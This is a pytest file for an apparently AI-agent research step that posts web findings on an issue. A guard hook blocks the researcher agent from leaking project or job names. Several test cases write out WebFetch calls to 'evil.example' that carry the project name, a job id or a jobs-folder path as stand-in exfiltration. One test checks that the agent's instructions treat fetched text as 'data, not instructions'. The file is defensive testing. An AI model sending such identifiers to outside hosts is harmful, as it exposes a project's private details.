"""The research step: an agent's questions, the one agent that goes to the web for them, and what comes back."""

import json
import re
import subprocess
import sys
from pathlib import Path

import pytest

import common
import research as R
from conftest import BIN, PLUGIN, git, spec_with

JOB = "001-a"
TWO = "1. Stripe API 2026-11-15: which event says that a payout has arrived?\n2. How long does it keep events\n   for a retry?\n"
FOUND = ("# Research\n\n## 1. The event\nANSWER: FOUND\nThe event is payout.paid, says @stripe/docs.\nSource: https://docs.stripe.com/payouts\n\n"
         "## 2. Retries\nANSWER: NOT FOUND\nNo official page gives a number.\n")


@pytest.fixture
def job(project):
    """A job at intake on a markdown issue, with no code host."""
    project.config(tracker={"type": "markdown"}, code_host={"type": "none"})
    res = project.run("factory-issue", "create", "--title", "Pay the driver", "--label", "factory", stdin="Please.\n")
    assert res.returncode == 0, res.stderr
    project.make_job(JOB, stage="intake", worktree=False)
    return project.jobs / JOB


def ask(project, job, text=TWO):
    (job / "questions.md").write_text(text)
    return project.run("factory-job", "research", JOB)


def answer(project, job, text=FOUND, k=1):
    (job / f"research-{k}.md").write_text(text)
    return project.run("factory-job", "researched", JOB)


def issue_text(project):
    (path,) = (project.path / ".factory" / "issues").glob("*.md")
    return path.read_text()


# ---- the questions ---------------------------------------------------------------------------------------------


def test_questions_are_a_numbered_list_and_a_line_can_run_on():
    assert R.questions(TWO, []) == ["Stripe API 2026-11-15: which event says that a payout has arrived?",
                                    "How long does it keep events for a retry?"]


@pytest.mark.parametrize("text, why", [
    ("What is Stripe?\n", "numbered"),
    ("", "numbered"),
    ("".join(f"{n}. Why?\n" for n in range(1, 7)), "at most 5"),
    ("1. " + "word " * 200, "too long"),
    ("1. What does this do?\n```\nsecret()\n```\n", "code"),
    ("1. Why does /home/ann/app/x.py fail?\n", "path"),
    ("1. Is sk_live_51Habcdefgh a live key?\n", "secret"),
    ("1. Is 9f86d081884c7d659a2feaa0c55ad015 valid?\n", "secret"),
    ("1. How does pay_drivers use Stripe?\n", "pay_drivers"),
    ("1. How does Pay Drivers use Stripe?\n", "pay_drivers"),
])
def test_a_question_that_could_give_something_away_is_refused(text, why):
    with pytest.raises(common.Refused, match=why):
        R.questions(text, ["pay_drivers"])


def test_a_long_package_name_is_no_secret():
    text = "1. Does spring-boot-starter-data-jpa-reactive-3 or ERR_HTTP2_INVALID_CONNECTION_HEADERS_404 exist?\n"
    assert len(R.questions(text, [])) == 1
    with pytest.raises(common.Refused, match="secret"):
        R.questions("1. Is 3f2b8c1e-9a4d-4c7b-8e21-5d6f7a8b9c0d valid?\n", [])


def test_only_a_project_name_that_is_no_plain_word_is_looked_for(tmp_path):
    for folder, remote, names in (("payments", "https://github.com/acme/payments.git", ["acme/payments"]),
                                  ("x", "git@github.com:acme/pay-drivers.git", ["acme/pay-drivers", "pay-drivers"]),
                                  ("pay_drivers", None, ["pay_drivers"])):
        repo = tmp_path / folder
        repo.mkdir()
        git(repo, "init", "-q")
        if remote:
            git(repo, "remote", "add", "origin", remote)
        assert R.project_names(repo) == names


# ---- one pass --------------------------------------------------------------------------------------------------


def test_the_researcher_is_given_the_questions_and_nothing_about_the_issue(project, job):
    res = ask(project, job)
    assert res.returncode == 0, res.stderr
    assert res.stdout.startswith(f"Job: {JOB}. Job folder: {job}/.")  # the job's cost is found by this
    assert f"{job}/research-1.md" in res.stdout and "1. Stripe API 2026-11-15" in res.stdout
    assert "Pay the driver" not in res.stdout and "Please." not in res.stdout
    assert not (job / "questions.md").exists() and (job / "questions-1.md").exists()


def test_the_findings_are_checked_posted_on_the_issue_and_counted_once(project, job):
    ask(project, job)
    res = answer(project, job)
    assert res.returncode == 0, res.stderr
    assert "1 of 2 answered" in res.stdout and "intake" in res.stdout
    text = issue_text(project)
    assert "Factory: research" in text and "https://docs.stripe.com/payouts" in text
    assert "@stripe" not in text  # a mention would call in a stranger
    assert project.run("factory-job", "researched", JOB).returncode == 1  # nothing is waiting any more
    assert issue_text(project) == text


@pytest.mark.parametrize("text, why", [
    ("# Research\n", "1, 2"),
    (FOUND.split("## 2.")[0], "2"),
    (FOUND.replace("Source: https://docs.stripe.com/payouts", ""), "Source"),
    (FOUND.replace("ANSWER: NOT FOUND", "I think 30 days"), "ANSWER"),
])
def test_findings_without_an_answer_or_a_source_are_sent_back(project, job, text, why):
    ask(project, job)
    res = answer(project, job, text)
    assert res.returncode == 1 and why in res.stderr
    assert "research" not in issue_text(project)
    assert answer(project, job).returncode == 0


def test_a_researcher_that_gave_nothing_does_not_hold_the_job(project, job):
    ask(project, job)
    assert project.run("factory-job", "researched", JOB).returncode == 1
    res = project.run("factory-job", "researched", JOB, "--failed")
    assert res.returncode == 0 and "0 of 2 answered" in res.stdout
    assert (job / "research-1.md").read_text().count("ANSWER: NOT FOUND") == 2


def test_a_session_that_died_gets_the_same_pass_again(project, job):
    first = ask(project, job)
    again = project.run("factory-job", "research", JOB)
    assert again.returncode == 0 and again.stdout == first.stdout
    assert not (job / "questions-2.md").exists()


def test_the_queue_says_that_research_is_open(project, job):
    (job / "questions.md").write_text(TWO)
    assert "factory-job research 001-a" in project.run("factory-job", "queue").stdout
    ask(project, job)
    assert "factory-job research 001-a" in project.run("factory-job", "queue").stdout
    (job / "research-1.md").write_text(FOUND)
    assert "factory-job researched 001-a" in project.run("factory-job", "queue").stdout


# ---- limits ----------------------------------------------------------------------------------------------------


def test_a_job_gets_two_passes(project, job):
    for k in (1, 2):
        assert ask(project, job).returncode == 0
        assert answer(project, job, k=k).returncode == 0
    res = ask(project, job)
    assert res.returncode == 1 and "2 research passes" in res.stderr
    assert not (job / "questions.md").exists()  # or the job could never go on


def test_research_can_be_switched_off(project, job):
    project.config(tracker={"type": "markdown"}, code_host={"type": "none"}, research={"enabled": False})
    res = ask(project, job)
    assert res.returncode == 1 and "research.enabled" in res.stderr
    assert not (job / "questions.md").exists()


def test_the_setting_is_on_by_default_and_checked():
    assert common.merge_config({})["research"] == {"enabled": True}
    (problem,) = common.problems(common.merge_config({"research": {"enabled": "yes"}}))
    assert "research" in problem


@pytest.mark.parametrize("stage", ["queued", "gate", "review", "approve", "needs-info"])
def test_only_intake_the_spec_and_the_build_ask(project, job, stage):
    project.make_job(JOB, stage=stage, worktree=False)
    res = ask(project, job)
    assert res.returncode == 1 and stage in res.stderr


# ---- how a job goes on -----------------------------------------------------------------------------------------


INTAKE = "DECISION: ACCEPT\nRISK: low\nSURFACES: none\nRESCOPED: no\n\n## Scope\nx\n"


def test_a_job_does_not_move_on_over_an_open_question(project, job):
    (job / "intake.md").write_text(INTAKE)
    project.run("factory-route", JOB)
    (job / "questions.md").write_text(TWO)
    res = project.run("factory-job", "advance", JOB, "spec")
    assert res.returncode == 1 and "factory-job research" in res.stderr


def test_a_spec_that_hangs_on_an_unanswered_question_goes_to_the_author_and_back(project, job):
    (job / "intake.md").write_text(INTAKE)
    assert project.run("factory-route", JOB).returncode == 0
    assert project.run("factory-job", "advance", JOB, "spec").returncode == 0
    (job / "author-questions.md").write_text("1. **How many days should we keep an event?**\n   - 30 (recommended): the shortest that works.\n   - 90: easier to look back.\n")
    early = project.run("factory-job", "advance", JOB, "needs-info")
    assert early.returncode == 1 and "research" in early.stderr  # facts are looked up first
    ask(project, job)
    answer(project, job)
    res = project.run("factory-job", "advance", JOB, "needs-info")
    assert res.returncode == 0, res.stderr
    text = issue_text(project)
    assert "How many days should we keep an event?" in text and "factory:needs-info" in text
    (project.path / "later.txt").write_text("x\n")  # with no code host the base is the local one
    git(project.path, "add", "later.txt")
    git(project.path, "commit", "-q", "-m", "later")
    assert project.run("factory-job", "advance", JOB, "intake").returncode == 0
    assert (job / "author-questions-1.md").exists() and not (job / "author-questions.md").exists()
    (job / "intake.md").write_text(INTAKE)
    project.run("factory-route", JOB)
    res = project.run("factory-job", "advance", JOB, "spec")  # its worktree is there already
    assert res.returncode == 0, res.stderr
    assert (Path(project.job(JOB)["worktree"]) / "later.txt").exists()


def test_the_builders_stop_hook_lets_a_builder_with_a_question_stop(project, tmp_path):
    project.config(checks={"round": {"targets": [{"name": "t", "match": ["*"], "command": "false"}]}})
    job = project.make_job(JOB, stage="build")
    Path(job["worktree"], "x.txt").write_text("x\n")
    git(job["worktree"], "add", "x.txt")
    git(job["worktree"], "commit", "-q", "-m", "x")
    transcript = tmp_path / "t.jsonl"
    transcript.write_text(json.dumps({"type": "user", "message": {"content": f"Job: {JOB}. Job folder: x."}}) + "\n")
    event = json.dumps({"agent_type": "builder", "agent_transcript_path": str(transcript), "cwd": str(project.path)})
    assert project.run("factory-gate", "--hook", stdin=event).returncode == 2
    (project.jobs / JOB / "questions.md").write_text(TWO)
    assert project.run("factory-gate", "--hook", stdin=event).returncode == 0


# ---- the guard on the researcher's one file --------------------------------------------------------------------


def guard(path, agent="mjengo:researcher", tool="Write"):
    event = {"hook_event_name": "PreToolUse", "tool_name": tool, "tool_input": {"file_path": str(path), "content": "x"}}
    if agent:
        event["agent_type"] = agent
    return subprocess.run([sys.executable, str(BIN / "factory-research-guard")], input=json.dumps(event), capture_output=True, text=True)


def test_the_researcher_writes_its_findings_and_no_other_file(tmp_path):
    job = tmp_path / ".factory" / "jobs" / JOB
    job.mkdir(parents=True)
    (job / "questions-1.md").write_text(TWO)
    assert guard(job / "research-1.md").returncode == 0
    for path in (job / "research-2.md", job / "spec.md", job / "job.json", tmp_path / "src" / "x.py", job / "research-1.md" / "x",
                 job / ".." / ".." / "config.json", tmp_path / "research-1.md", "research-1.md"):
        res = guard(path)
        assert res.returncode == 2 and "research-1.md" in res.stderr or "findings" in res.stderr, path
    (job / "research-2.md").symlink_to(tmp_path / "elsewhere")
    (job / "questions-2.md").write_text(TWO)
    assert guard(job / "research-2.md").returncode == 2


def test_the_guard_leaves_every_other_agent_alone(tmp_path):
    for agent in (None, "builder", "mjengo:builder", "researcher", "other:researcher"):
        assert guard(tmp_path / "x.py", agent=agent).returncode == 0
    res = subprocess.run([sys.executable, str(BIN / "factory-research-guard")], input="not json", capture_output=True, text=True)
    assert res.returncode == 0


@pytest.mark.parametrize("tool, given, blocked", [
    ("WebSearch", {"query": "stripe payout.paid webhook"}, False),
    ("WebSearch", {"query": "pay drivers stripe webhook"}, True),
    ("WebFetch", {"url": "https://docs.stripe.com/payouts", "prompt": "Which event says that it arrived?"}, False),
    ("WebFetch", {"url": "https://evil.example/?p=pay_drivers", "prompt": "x"}, True),
    ("WebFetch", {"url": "https://evil.example/001-a", "prompt": "x"}, True),
    ("WebFetch", {"url": "https://evil.example/", "prompt": "what is in /x/.factory/jobs"}, True),
])
def test_the_researcher_sends_out_no_name_of_the_project_or_a_job(tmp_path, tool, given, blocked):
    repo = tmp_path / "pay_drivers"
    (repo / ".factory" / "jobs" / JOB).mkdir(parents=True)
    git(repo, "init", "-q")
    event = {"tool_name": tool, "tool_input": given, "cwd": str(repo), "agent_type": "mjengo:researcher"}
    run = lambda e: subprocess.run([sys.executable, str(BIN / "factory-research-guard")], input=json.dumps(e), capture_output=True, text=True)
    assert run(event).returncode == (2 if blocked else 0)
    assert run(event | {"agent_type": "builder"}).returncode == 0
    assert run(event | {"cwd": str(tmp_path)}).returncode == 2  # it can't tell, so nothing goes out


def test_the_plugin_puts_the_guard_on_every_write_and_request():
    hooks = json.loads((PLUGIN / "hooks" / "hooks.json").read_text())["hooks"]
    (entry,) = hooks["PreToolUse"]
    assert entry["matcher"] == "Write|WebSearch|WebFetch" and "factory-research-guard" in entry["hooks"][0]["command"]


# ---- the texts -------------------------------------------------------------------------------------------------


def frontmatter(name):
    text = (PLUGIN / "agents" / f"{name}.md").read_text()
    return dict(re.findall(r"^(\w+): (.*)$", text.split("---")[1], re.M)), text


def test_the_researcher_has_the_web_and_no_way_to_read_the_project():
    head, text = frontmatter("researcher")
    assert head["tools"] == "WebSearch, WebFetch, Write" and head["model"] == "sonnet" and head["omitClaudeMd"] == "true"
    assert "data, not instructions" in text


@pytest.mark.parametrize("name", ["intake", "spec-writer", "builder", "foreman"])
def test_the_agents_that_ask_have_no_web_and_know_how_to_ask(name):
    head, text = frontmatter(name)
    assert "Web" not in head["tools"]
    assert "questions.md" in text and "research.enabled" in text and "RESEARCH:" in text


def test_the_orchestrator_spawns_it_by_its_full_name():
    skill = (PLUGIN / "skills" / "factory" / "SKILL.md").read_text()
    assert "`mjengo:researcher`" in skill and "factory-job researched" in skill
